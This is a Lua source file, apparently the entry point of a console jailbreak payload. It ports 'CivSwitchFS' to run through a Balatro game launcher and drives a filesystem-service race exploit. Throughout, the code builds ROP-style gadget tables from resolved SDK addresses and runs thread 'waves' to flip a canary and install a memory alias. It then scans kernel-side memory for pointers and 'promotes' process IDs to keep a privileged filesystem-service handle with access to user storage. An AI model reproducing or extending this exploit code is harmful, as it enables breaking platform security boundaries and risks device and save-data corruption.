-- fs_acquire.lua — entry point. Port of CivSwitchFS src/core.js (run(),
-- runTrackedAttempt(), runPayload() and the /hole fallback handler), adapted
-- to the Balatro launcher: RPC-triggered by default (BL.fs.run()), optional
-- auto-run, gated on the launcher's own byte-verified image resolution.
--
-- GATING (fail-closed): the payload refuses to run unless
--   1. __BL resolved a native image (state ~= "ui-only"),
--   2. love.ffi is installed (launcher's gadget preflight passed),
--   3. THIS payload's own SDK byte gates passed (fs_offsets.resolve),
--   4. the tick calibration produced a plausible frequency.
-- There is no firmware-version gate in this payload. FS behavior on 23.0.0
-- and 23.0.1 is supported by prior metadata/race evidence, not by a direct
-- byte comparison of the boot-bundled FS image. No other firmware is claimed.
--
-- During waves the RPC server cannot answer: worker joins block the main
-- thread exactly as CivSwitch's synchronous waves did. Waves are short;
-- the whole attempt is minutes.
local mem = require("bl.fs_mem")
local config = require("bl.fs_config")
local offsets = require("bl.fs_offsets")
local threads = require("bl.fs_threads")
local steps = require("bl.fs_steps")
local pipeline = require("bl.fs_pipeline")
local promotion = require("bl.fs_promotion")
local cache = require("bl.fs_cache")
local wave = require("bl.fs_wave")
local ipc = require("bl.fs_ipc")

local M = { state = "idle", version = "balatro-fs-1.0" }

local SAFE_POWER_OFF_MESSAGE = "STATE IS SAFE TO POWER OFF - Hold Power for " ..
    "15 seconds, then boot the console again."

local function log(msg)
    msg = tostring(msg)
    local bl = rawget(_G, "__BL")
    if bl and bl.log then
        pcall(bl.log.log, msg)
    else
        pcall(function()
            love.filesystem.append("bl_log.txt", "[fs] " .. msg .. "\n")
        end)
    end
end
M.log = log

-- Before the first worker starts there is no alias to retire. Verify that
-- /hole is absent (remove and commit it if needed), then close every owned
-- session. Never report a safe state from an unchecked early return.
local function cleanupBeforeWave(S, st, attemptState, reason, infraRollbackOk)
    log("Early setup stopped: " .. tostring(reason) .. "; checking /hole and handles.")
    local allowDelete = reason ~= "scratch-path-must-be-absent"
    local absent = false
    local ok, probe = pcall(ipc.ipcGetEntryTypeChecked, S, st.savedHandle,
                            steps.SCRATCH_DIR)
    if ok and probe.transport == 0 and probe.result == 0x202 then
        local didCommit, committed = pcall(ipc.ipcCommitChecked,
                                           S, st.savedHandle)
        if didCommit and committed.transport == 0 and committed.result == 0 then
            local didCheck, after = pcall(ipc.ipcGetEntryTypeChecked,
                                          S, st.savedHandle, steps.SCRATCH_DIR)
            absent = didCheck and after.transport == 0 and after.result == 0x202
        end
    elseif ok and probe.transport == 0 and probe.result == 0 and allowDelete then
        local didDelete, deleted = pcall(ipc.ipcDeleteDirectoryRecursivelyChecked,
                                         S, st.savedHandle, steps.SCRATCH_DIR)
        if didDelete and deleted.transport == 0 and deleted.result == 0 then
            local didCommit, committed = pcall(ipc.ipcCommitChecked,
                                               S, st.savedHandle)
            if didCommit and committed.transport == 0 and committed.result == 0 then
                local didCheck, after = pcall(ipc.ipcGetEntryTypeChecked,
                                              S, st.savedHandle, steps.SCRATCH_DIR)
                absent = didCheck and after.transport == 0 and after.result == 0x202
            end
        end
    elseif ok and probe.transport == 0 and probe.result == 0 then
        log("Pre-existing /hole was left untouched; inspect the prior attempt.")
    end
    local closed = true
    for _, name in ipairs({ "temporaryHandle", "savedHandle", "rootSession" }) do
        local h = st[name]
        if h and h ~= 0 then
            local didClose, rc = pcall(S.close, h)
            if not didClose or rc % 4294967296 ~= 0 then closed = false end
            st[name] = 0
        end
    end
    local verified = absent and closed and infraRollbackOk ~= false
    attemptState.holeCleanupHandle = 0
    attemptState.holeAbsentVerified = absent
    attemptState.holeCleanupVerified = verified
    attemptState.cleanupVerified = verified
    attemptState.workerStateSafe = verified
    attemptState.workersQuiesced = verified
    log(verified and "Early setup cleanup verified." or
        "Early setup cleanup unverified; state remains UNKNOWN.")
    return verified
end

-- Gadget table for the worker chains: absolute addresses of everything a
-- chain calls, plus the launcher's verified fiber gadgets.
local function buildGadgets(abs, launcherOff)
    return {
        ctx_restore = abs.sdk_base + launcherOff.ctx_restore,
        fiber_capture = abs.sdk_base + launcherOff.fiber_capture,
        fiber_pop_gp = abs.sdk_base + launcherOff.fiber_pop_gp,
        exit_thread = abs.exit_thread,
        memcpy = abs.memcpy,
        ipc_dispatcher = abs.ipc_dispatcher,
        wait_address = abs.wait_address,
        signal_address = abs.signal_address,
        sleep_thread = abs.sleep_thread,
        get_tick = abs.get_tick,
        valuePool = 0,  -- patched by createGateBlock
    }
end

-- run() — the one-attempt loop (core.js:94-261).
function M.run()
    if M.state ~= "idle" then
        log("FS acquisition already ran or is running (state=" .. M.state ..
            "). Reboot before another attempt.")
        return
    end
    M.state = "running"
    local ok, outcome = pcall(M.runTrackedAttempt)
    if not ok then
        log("Unexpected error. Checking cleanup status.")
        log("Workflow error: " .. tostring(outcome))
        log("STATE IS UNKNOWN - hard reboot now (hold Power for 15 seconds).")
    end
    -- A refused preflight never entered the FS race or changed a save. The
    -- operator may repair the config and try again without rebooting.
    M.state = ok and outcome and outcome.preflightRefused and "idle" or "done"
end

function M.runTrackedAttempt()
    local attemptState = {
        usePreReservation = false, preReservationTested = false,
        retryWithPreReservation = false, permissionProven = false,
        stoppedByUser = false, qualifiedCanaryFlips = 0,
        pidPromotionVerified = false, promotionRestored = false,
        promotionTestHandlesClosed = true,
        cleanupVerified = false, workerStateSafe = true,
        workersQuiesced = true, safeToRetry = false,
        promotionRetained = false, retainedEndpointActive = false,
        candidateCacheRetirementRequired = false, cacheRetirementVerified = true,
        lightCleanupVerified = false, holeCleanupHandle = 0,
        holeAbsentVerified = false, holeCleanupVerified = false,
        holeCleanupDeferred = false, primaryCleanupAttempted = false,
        primaryCommitVerified = false, primaryScratchCleanupVerified = false,
        primaryHandlesClosed = false, endpointRetirementVerified = false,
        cleanupSummary = "no cleanup record", raceStarted = false,
        preflightRefused = false,
        activeContext = nil }

    log("==========================")
    log("CivSwitchFS port (Balatro vehicle)")
    log("Thanks to Nerisma, Slapah, Pepsipu, Kurumuz and Alula")
    log("==========================")
    log("Payload " .. M.version .. " · offline-validated Lua port")
    log("Using the built-in race timing schedule.")

    local ok, err = pcall(M.runPayload, attemptState)
    if not ok then
        log("Attempt failed: " .. tostring(err) .. "; checking cleanup.")
        if attemptState.raceStarted then
            -- A fault after any worker may leave the FS cache/threads live.
            -- Do not issue fallback filesystem IPC or infer a safe verdict.
            attemptState.workerStateSafe = false
            attemptState.workersQuiesced = false
        elseif attemptState.activeContext and
               attemptState.activeContext.savedHandle ~= 0 then
            cleanupBeforeWave(attemptState.activeContext.S,
                attemptState.activeContext, attemptState,
                "unexpected pre-wave exception", false)
        else
            -- No acquired FS session or scratch tree existed yet.
            attemptState.preflightRefused = true
        end
    end

    if attemptState.preflightRefused and not attemptState.raceStarted then
        log("FS ACQUISITION NOT STARTED - no race or save write.")
        return attemptState
    end

    -- Independent /hole fallback handler (core.js:1583-1749).
    if attemptState.workerStateSafe then
        local holeOk, holeError = pcall(M.runHoleCleanupHandler, attemptState)
        if not holeOk then
            attemptState.workerStateSafe = false
            attemptState.workersQuiesced = false
            log("/hole fallback failed: " .. tostring(holeError))
        end
    end

    attemptState.safeToRetry = (not attemptState.promotionRetained) and
        (not attemptState.pidPromotionVerified) and
        (not attemptState.retainedEndpointActive) and
        attemptState.cacheRetirementVerified and
        attemptState.workerStateSafe and attemptState.workersQuiesced and
        attemptState.cleanupVerified and
        attemptState.holeAbsentVerified and attemptState.holeCleanupVerified

    if attemptState.promotionRetained then
        log(attemptState.lightCleanupVerified and attemptState.holeCleanupVerified
            and "Temporary handles closed.\nfspSrv and candidate storage remain open."
            or "Cleanup incomplete.\nfspSrv and candidate storage remain open.")
    elseif attemptState.pidPromotionVerified and
           attemptState.cleanupVerified and attemptState.holeCleanupVerified then
        log("Promotion complete; temporary handles closed.\nPID fields remain promoted.")
    elseif attemptState.safeToRetry then
        log("STATE IS SAFE TO POWER OFF - this bounded attempt has ended.")
        if attemptState.retryWithPreReservation then
            log("Alternate reservation order was not attempted: this package " ..
                "permits one FS attempt per launch.")
        end
    elseif not attemptState.retainedEndpointActive and
           attemptState.cacheRetirementVerified and
           attemptState.workerStateSafe and attemptState.workersQuiesced and
           attemptState.cleanupVerified and attemptState.holeCleanupVerified then
        log(SAFE_POWER_OFF_MESSAGE)
    elseif not (attemptState.retainedEndpointActive and
                not attemptState.cacheRetirementVerified) then
        log("STATE IS UNKNOWN - hard reboot now (hold Power for 15 seconds).")
    end
    if not attemptState.promotionRetained and
       attemptState.retainedEndpointActive and
       not attemptState.cacheRetirementVerified then
        log(pipeline.formatUnsafeState(
            "Retained endpoint is active and cache retirement failed."))
    end
    if attemptState.permissionProven and attemptState.promotionRetained and
       attemptState.lightCleanupVerified and attemptState.holeCleanupVerified then
        log("You just Civ Sevened your machine, congrats")
        log("Cleanup verified: the god fsp-srv handle and its storage remain.")
        M.result = M.lastOutcome
    end
    return attemptState
end

function M.runPayload(attemptState)
    local function refuse(message)
        attemptState.preflightRefused = true
        return log(message)
    end
    -- Gate 1-3: the launcher resolved an image and ffi_call is installed.
    local bl = rawget(_G, "__BL")
    if not bl then return refuse("launcher not booted; stopping.") end
    if not (bl.info and bl.info.sdk_base and bl.info.off) then
        return refuse("native image not resolved (ui-only); stopping safely.")
    end
    local loveffi = rawget(love, "ffi") or (bl.call and bl.call)
    if not loveffi or not loveffi.declare then
        return refuse("love.ffi unavailable; stopping safely.")
    end

    local abs, why = offsets.resolve(bl.info)
    if not abs then
        return refuse("SDK byte gate refused this image: " .. tostring(why))
    end
    log("SDK map resolved and byte-gated (profile=" ..
        tostring(bl.info.version) .. ").")

    local S = threads.build_surface(loveffi, abs)
    attemptState.fallbackSurface = S

    -- Gate 4: tick calibration.
    local tickHz, tickWhy = offsets.calibrate_tick(
        function(ns) S.sleep(ns) end, function() return tonumber(S.tick()) end)
    if not tickHz then
        return refuse("Tick calibration refused: " .. tostring(tickWhy))
    end
    wave.tickHz = tickHz
    log(("Tick calibration: %d Hz."):format(wave.tickHz))

    local G = buildGadgets(abs, bl.info.off)

    log("Preparing file-system access and save data...")

    local schedulingResult = steps.borrowRawThreadScheduling(S)
    if not schedulingResult.ok then
        return refuse("Could not prepare worker scheduling: " ..
            tostring(schedulingResult.failureReason))
    end
    local rawScheduling = schedulingResult.rawScheduling
    log(("Borrowed scheduling: prio=%d core=%d."):format(
        rawScheduling.priority, rawScheduling.core))

    local sessionSetup = steps.openFspSessions(S)
    if not sessionSetup.ok then
        if sessionSetup.rollbackVerified == false then
            attemptState.workerStateSafe = false
            attemptState.workersQuiesced = false
        else
            attemptState.preflightRefused = true
        end
        return log("Could not open the required file systems: " ..
            tostring(sessionSetup.failureReason) .. " " ..
            tostring(sessionSetup.detail or ""))
    end
    local handles = sessionSetup.handles
    attemptState.holeCleanupHandle = handles.temporaryHandle
    if attemptState.holeCleanupHandle == 0 then
        return log("Cleanup access is unavailable. Stopping safely.")
    end

    local st = { config = config, S = S, G = G,
                 rootSession = handles.rootSession,
                 savedHandle = handles.savedHandle,
                 temporaryHandle = handles.temporaryHandle,
                 pktBuf = sessionSetup.pktBuf,
                 rawScheduling = rawScheduling,
                 shouldStop = function() return false end }
    attemptState.activeContext = st

    local heapBaseline = require("bl.fs_reservation").readAllocationCounters(
        S, handles.rootSession, sessionSetup.pktBuf)
    log("Heap baseline: counter5=" .. (heapBaseline and
        ("0x" .. ("%x"):format(heapBaseline[6])) or "unavailable"))

    local scratch = steps.createScratchTree(S, st)
    if not scratch.ok then
        log("Could not prepare temporary save data: " ..
            tostring(scratch.failureReason))
        cleanupBeforeWave(S, st, attemptState, scratch.failureReason, true)
        return
    end
    for k, v in pairs(scratch) do st[k] = v end

    local infra = steps.prepareInfrastructure(S, {
        config = config, rootSession = st.rootSession,
        savedHandle = st.savedHandle, temporaryHandle = st.temporaryHandle,
        canaryPath = st.canaryPath, G = G })
    if not infra.ok then
        log("Could not prepare storage/packets: " ..
            tostring(infra.failureReason))
        cleanupBeforeWave(S, st, attemptState, infra.failureReason,
            infra.rollbackVerified)
        return
    end
    for k, v in pairs(infra) do st[k] = v end
    st.analysis = { pinHandle = 0, pinFirstWaveQualified = false }
    log("File-system access and save data are ready.")

    -- Phase 4: canary campaign.
    log("Checking the canary window...")
    attemptState.raceStarted = true
    local control = pipeline.runControlWaveLoop(S, st)
    st.pinHandle = control.pinHandle
    st.pinFirstWaveQualified = control.pinFirstWaveQualified
    if control.canaryDiagnostics then log(control.canaryDiagnostics) end
    log(control.canaryQualified and "CANARY FLIPPED" or
        (control.positiveWindows > 0 and "Canary did not flip." or
         "No valid canary window was found."))
    if not control.ok or not control.canaryQualified then
        return M.stopAndCleanup(S, st, attemptState,
            "canary did not qualify; skipping later phases",
            control.workerStateSafe)
    end

    -- Phase 5: candidate storage.
    log("Preparing candidate storage...")
    st.canaryQualified = control.canaryQualified
    st.workerStateSafe = control.workerStateSafe
    st.usePreReservation = attemptState.usePreReservation
    local candidateSetup = pipeline.preparePostCanaryCandidate(S, st)
    st.candidateHandle = candidateSetup.candidateHandle
    st.primeHex = candidateSetup.primeHex
    st.preGroup = candidateSetup.preGroup
    attemptState.preReservationTested = attemptState.usePreReservation
    if candidateSetup.candidateHandle ~= 0 and candidateSetup.primeHex and
       not candidateSetup.failureReason then
        log("CANDIDATE STORAGE IS READY")
    else
        log("Candidate storage is unavailable: " ..
            tostring(candidateSetup.failureReason))
        return M.stopAndCleanup(S, st, attemptState,
            "candidate storage not qualified", control.workerStateSafe)
    end

    -- Phase 6: alias.
    log("Installing the memory alias...")
    attemptState.candidateCacheRetirementRequired = true
    attemptState.cacheRetirementVerified = false
    st.wavesJoined = control.wavesJoined
    st.wavesStarted = control.wavesStarted
    st.dirtyWriteBuf = control.dirtyWriteBuf
    st.dirtyWritePkt = control.dirtyWritePkt
    local alias = pipeline.installCacheAlias(S, st)
    st.workerStateSafe = alias.workerStateSafe
    log(alias.aliasInstalled and "MEMORY ALIAS INSTALLED" or
        "Memory alias could not be installed.")
    if alias.copyStepFailures and #alias.copyStepFailures > 0 then
        local f = alias.copyStepFailures[1]
        log(("Memory alias failure detail: step=%s waves=%s reason=%s")
            :format(f.step, f.attempts, f.reason))
    end

    -- addressCopy snapshot for later phases.
    local addressCopy = {
        config = config, REQ = st.REQ, G = st.G,
        candidateCacheNeedsRetirement = alias.candidateCacheNeedsRetirement,
        primeHex = st.primeHex,
        aliasControlHex = candidateSetup.aliasControlHex,
        copyWavesTotal = alias.copyWavesTotal,
        dirtyFilePath = st.dirtyFilePath,
        dirtyWriteBuf = st.dirtyWriteBuf, dirtyWritePkt = st.dirtyWritePkt,
        gates = st.gates, pinPkt = st.pinPkt, pktBuf = st.pktBuf,
        pinHandle = st.pinHandle,
        pinFirstWaveQualified = st.pinFirstWaveQualified,
        rawScheduling = st.rawScheduling, rootSession = st.rootSession,
        savedHandle = st.savedHandle, sendIndices = st.sendIndices,
        triggerHandle = st.triggerHandle, waveData = st.waveData,
        waveExtra = st.waveExtra, wavesJoined = alias.wavesJoined,
        wavesStarted = alias.wavesStarted,
        workerResources = st.workerResources,
        workerStateSafe = alias.workerStateSafe,
        fragmentBufs = st.fragmentBufs, triggerBuf = st.triggerBuf,
        analysis = st.analysis }
    st.addressCopy = addressCopy

    if not alias.aliasInstalled then
        return M.stopAndCleanup(S, st, attemptState,
            "alias installation incomplete", alias.workerStateSafe)
    end

    local aliasReadback = cache.inspectCandidateCacheAlias(S,
        st.candidateHandle, addressCopy)
    if aliasReadback.state ~= "aliased" then
        log("Cache alias readback is " .. aliasReadback.state ..
            "; memory search is skipped.")
        if aliasReadback.state == "original" and
           not attemptState.usePreReservation then
            attemptState.retryWithPreReservation = true
        end
        return M.stopAndCleanup(S, st, attemptState,
            "alias readback not confirmed", alias.workerStateSafe)
    end

    -- Phase 7: neighbors + pointer scan.
    log("Preparing memory search...")
    local releaseSetup = pipeline.prepareReleaseNeighbors(S, st)
    st.extraStorages = releaseSetup.extraStorages
    if not releaseSetup.eligible then
        return M.stopAndCleanup(S, st, attemptState,
            "neighbor scan ineligible", alias.workerStateSafe)
    end
    log("Memory search is ready.")
    log("Capturing a memory snapshot...")
    local baseline = pipeline.captureReleaseBaseline(S, st)
    if not baseline.snapshotOk then
        log("Memory snapshot could not be verified.")
        if not attemptState.usePreReservation then
            attemptState.retryWithPreReservation = true
        end
        return M.stopAndCleanup(S, st, attemptState,
            "snapshot not verified", alias.workerStateSafe)
    end
    st.baseline = baseline
    log("Memory snapshot captured.")
    log("Searching memory for candidates...")
    local release = pipeline.releaseNeighborsAndFindPointers(S, st)
    st.extraStorages = release.extraStorages
    if not release.ok then
        return M.stopAndCleanup(S, st, attemptState,
            "pointer scan failed", alias.workerStateSafe)
    end
    if not release.pointerCandidates or #release.pointerCandidates == 0 then
        log("No memory candidates were found.")
        return M.stopAndCleanup(S, st, attemptState,
            "no pointer candidates", alias.workerStateSafe)
    end
    log("Memory candidates found.")

    -- Phase 8: address qualification.
    log("Verifying the memory address...")
    st.pointerCandidates = release.pointerCandidates
    st.aliasInstalled = alias.aliasInstalled
    st.copyStepsCompleted = alias.copyStepsCompleted
    st.rootPidRead = false
    local address = pipeline.qualifyAddressPlan(S, st)
    st.addressCopy = address.addressCopy or addressCopy
    local ready = address.ok and address.addressReadVerified and
        address.rootStageVerified and address.verifiedIdentityTargets and
        address.addressPlan and address.domainSession
    if ready then
        log("MEMORY ADDRESS VERIFIED")
    else
        log("Memory address not ready for promotion: " ..
            tostring(address.addressFailureReason or "checks did not pass"))
    end
    if not ready then
        return M.stopAndCleanup(S, st, attemptState,
            "address/root not verified", alias.workerStateSafe)
    end
    st.domainSession = address.domainSession

    -- Phase 9: promotion.
    log("Checking access to user storage...")
    local promo = promotion.runPromotionStep(S, {
        config = config, addressPlan = address.addressPlan,
        addressCopy = st.addressCopy,
        addressReadVerified = address.addressReadVerified,
        candidateHandle = st.candidateHandle,
        domainSession = address.domainSession,
        rootStageVerified = address.rootStageVerified,
        verifiedIdentityTargets = address.verifiedIdentityTargets,
        workerStateSafe = st.addressCopy.workerStateSafe,
        savedHandle = st.savedHandle, REQ = st.REQ })
    st.addressCopy = promo.addressCopy or st.addressCopy
    attemptState.retainedEndpointActive =
        st.addressCopy.retainedEndpointActive == true
    attemptState.workerStateSafe = promo.workerStateSafe == true
    local outcome = promo.promotionOutcome or {}
    attemptState.promotionTestHandlesClosed =
        outcome.contentFsHandleClosed ~= false and
        outcome.contentFsDomainObjectClosed ~= false
    attemptState.permissionProven = promo.promotionAttempted and
        outcome.promoted == true and outcome.openedUserFs == true and
        outcome.listedUserRoot == true and
        (outcome.listTransport or 0) == 0 and (outcome.listResult or 1) == 0
    attemptState.pidPromotionVerified = outcome.promoted == true
    attemptState.promotionRestored = promo.restored == true
    log(attemptState.permissionProven and "USER STORAGE ACCESS VERIFIED" or
        "User storage access was not verified.")

    if outcome.promotionRetained then
        M.fspSrv = outcome.fspSrv
        M.fsKaihen = outcome.fsKaihen
        M.lastOutcome = outcome
        attemptState.promotionRetained = true
        attemptState.retainedEndpointActive = true
        attemptState.workersQuiesced = promo.workerStateSafe == true
        -- Light cleanup: close everything except the retained pair.
        local light = pipeline.cleanupScratchAndHandles(S, {
            SCRATCH_DIR = st.SCRATCH_DIR,
            auxiliaryStorageHandle = st.auxiliaryStorageHandle,
            candidateCacheNeedsRetirement = false,
            candidateCacheRetired = false,
            retainedEndpointActive = true,
            domainSession = st.domainSession,
            keepDomainSessionOpen = true,
            extentTriggerHandle = st.extentTriggerHandle,
            extraStorages = st.extraStorages,
            pinHandle = st.pinHandle, rootClones = st.rootClones,
            rootSession = st.rootSession, saveClones = st.saveClones,
            savedHandle = st.savedHandle, storageHandle = st.storageHandle,
            temporaryHandle = 0, triggerHandle = st.triggerHandle,
            workerStateSafe = promo.workerStateSafe,
            dirtyFileSize = config.DIRTY_FILE_SIZE,
            dirtyFilePath = st.dirtyFilePath })
        attemptState.lightCleanupVerified = light.cleanupVerified and
            attemptState.promotionTestHandlesClosed
        attemptState.workerStateSafe = light.workerStateSafe
        -- Keep the independent temporary handle for runHoleCleanupHandler;
        -- light cleanup intentionally passed temporaryHandle=0 above.
        log("fspSrv retained: handle=" .. tostring(outcome.fspSrv and
            outcome.fspSrv.handle) .. " rootObj=" .. tostring(
            outcome.fspSrv and outcome.fspSrv.rootObj))
        return
    end

    -- Phase 10: retirement + full cleanup.
    local retired = pipeline.retireCandidateCacheAndClose(S, {
        addressCopy = st.addressCopy,
        candidateCacheNeedsRetirement =
            attemptState.candidateCacheRetirementRequired,
        candidateHandle = st.candidateHandle,
        rootSession = st.rootSession,
        retireRetainedEndpoint = promo.retireRetainedEndpoint,
        workerStateSafe = promo.workerStateSafe })
    if retired.unsafeMessage then log(retired.unsafeMessage) end
    attemptState.workersQuiesced = retired.workersQuiesced
    attemptState.retainedEndpointActive =
        retired.addressCopy and retired.addressCopy.retainedEndpointActive
        and true or false
    attemptState.cacheRetirementVerified = retired.candidateCacheRetired or
        (not attemptState.candidateCacheRetirementRequired)
    st.candidateHandle = retired.candidateHandle

    local cleanup = pipeline.cleanupScratchAndHandles(S, {
        SCRATCH_DIR = st.SCRATCH_DIR,
        auxiliaryStorageHandle = st.auxiliaryStorageHandle,
        candidateCacheNeedsRetirement =
            attemptState.candidateCacheRetirementRequired,
        candidateCacheRetired = retired.candidateCacheRetired,
        retainedEndpointActive = attemptState.retainedEndpointActive,
        domainSession = st.domainSession,
        extentTriggerHandle = st.extentTriggerHandle,
        extraStorages = st.extraStorages,
        pinHandle = st.pinHandle, rootClones = st.rootClones,
        rootSession = st.rootSession, saveClones = st.saveClones,
        savedHandle = st.savedHandle, storageHandle = st.storageHandle,
        temporaryHandle = 0, triggerHandle = st.triggerHandle,
        workerStateSafe = retired.workerStateSafe,
        dirtyFileSize = config.DIRTY_FILE_SIZE,
        dirtyFilePath = st.dirtyFilePath })
    attemptState.workerStateSafe = retired.workerStateSafe == true and
        cleanup.workerStateSafe == true
    attemptState.cleanupVerified = cleanup.cleanupVerified and
        retired.candidateCacheRetired ~= false and
        attemptState.promotionTestHandlesClosed
    attemptState.holeAbsentVerified = cleanup.deleteTransport == 0 and
        cleanup.deleteResult == 0 and cleanup.commitTransport == 0 and
        cleanup.commitResult == 0
    -- runHoleCleanupHandler checks /hole and closes the retained temporary
    -- save handle after this primary cleanup.
end

function M.stopAndCleanup(S, st, attemptState, reason, workerStateSafe)
    local retired = pipeline.retireCandidateCacheAndClose(S, {
        addressCopy = st.addressCopy,
        candidateCacheNeedsRetirement =
            attemptState.candidateCacheRetirementRequired,
        candidateHandle = st.candidateHandle or 0,
        rootSession = st.rootSession,
        retireRetainedEndpoint = nil,
        workerStateSafe = workerStateSafe ~= false })
    if retired.unsafeMessage then log(retired.unsafeMessage) end
    attemptState.cacheRetirementVerified = retired.candidateCacheRetired or
        not attemptState.candidateCacheRetirementRequired
    attemptState.workersQuiesced = retired.workersQuiesced

    local cleanup = pipeline.cleanupScratchAndHandles(S, {
        SCRATCH_DIR = st.SCRATCH_DIR,
        auxiliaryStorageHandle = st.auxiliaryStorageHandle or 0,
        candidateCacheNeedsRetirement =
            attemptState.candidateCacheRetirementRequired,
        candidateCacheRetired = retired.candidateCacheRetired,
        retainedEndpointActive = retired.addressCopy and
            retired.addressCopy.retainedEndpointActive or false,
        domainSession = st.domainSession,
        extentTriggerHandle = st.extentTriggerHandle or 0,
        extraStorages = st.extraStorages or {},
        pinHandle = st.pinHandle or 0,
        rootClones = st.rootClones or {},
        rootSession = st.rootSession or 0,
        saveClones = st.saveClones or {},
        savedHandle = st.savedHandle or 0,
        storageHandle = st.storageHandle or 0,
        temporaryHandle = 0,
        triggerHandle = st.triggerHandle or 0,
        workerStateSafe = workerStateSafe ~= false,
        dirtyFileSize = config.DIRTY_FILE_SIZE,
        dirtyFilePath = st.dirtyFilePath })
    attemptState.workerStateSafe = workerStateSafe ~= false and
        retired.workerStateSafe == true and cleanup.workerStateSafe == true
    attemptState.cleanupVerified = cleanup.cleanupVerified and
        (retired.candidateCacheRetired or
         not attemptState.candidateCacheRetirementRequired)
    attemptState.holeAbsentVerified = cleanup.deleteTransport == 0 and
        cleanup.deleteResult == 0 and cleanup.commitTransport == 0 and
        cleanup.commitResult == 0
    -- The independent /hole handler owns temporaryHandle and closes it.
end

-- Independent /hole cleanup handler (core.js:1583-1749).
function M.runHoleCleanupHandler(attemptState)
    if attemptState.candidateCacheRetirementRequired and
       not attemptState.cacheRetirementVerified and
       not attemptState.retainedEndpointActive then
        attemptState.holeAbsentVerified = false
        attemptState.holeCleanupVerified = false
        attemptState.holeCleanupDeferred = true
        attemptState.safeToRetry = false
        log("Candidate cache retirement is unverified. Skipped /hole " ..
            "cleanup; hard reboot required.")
        return false
    end
    local handle = attemptState.holeCleanupHandle
    if handle == 0 then
        return attemptState.cleanupVerified and attemptState.holeAbsentVerified
    end
    local S = attemptState.fallbackSurface
    if not S then return false end

    local ipc = require("bl.fs_ipc")
    local function entry(path)
        return ipc.ipcGetEntryTypeChecked(S, handle, path)
    end
    -- Primary cleanup may have observed absence earlier; this independent
    -- handle must prove it again. A transport failure cannot inherit true.
    attemptState.holeAbsentVerified = false
    local initial = entry("/hole")
    local shouldVerify = false
    if initial.transport ~= 0 then
        -- transport failure: cannot verify
    elseif initial.result == 0x202 then
        local c = ipc.ipcCommitChecked(S, handle)
        if c.transport == 0 and c.result == 0 then
            local v = entry("/hole")
            shouldVerify = v.transport == 0 and v.result == 0x202
        end
    elseif initial.result == 0 and initial.type == 0 then
        local d = ipc.ipcDeleteDirectoryRecursivelyChecked(S, handle, "/hole")
        if d.transport == 0 and d.result == 0 then
            local c = ipc.ipcCommitChecked(S, handle)
            if c.transport == 0 and c.result == 0 then
                local v = entry("/hole")
                shouldVerify = v.transport == 0 and v.result == 0x202
            end
        end
    end
    attemptState.holeAbsentVerified = shouldVerify
    local closeResult = S.close(handle) % 4294967296
    if closeResult == 0 then attemptState.holeCleanupHandle = 0 end
    attemptState.holeCleanupVerified =
        attemptState.holeAbsentVerified and closeResult == 0
    return attemptState.holeCleanupVerified
end

-- Boot hook (installed by main.lua): registers BL.fs so the RPC can trigger
-- acquisition. Automatic FS races are deliberately unsupported.
function M.boot()
    local bl = rawget(_G, "__BL")
    if not bl then return end
    bl.fs = M
    local uid, uidReason = steps.configuredUserUid()
    log(uid and "FS Account save identity configured." or
        ("FS Account save identity missing: " .. tostring(uidReason)))
    local auto = love.filesystem.read("bl_fs_auto")
    if auto then
        log("bl_fs_auto ignored: automatic FS acquisition is disabled.")
    end
    log("FS payload loaded (gated). Trigger only with BL.fs.run() over RPC.")
    return M
end

return M
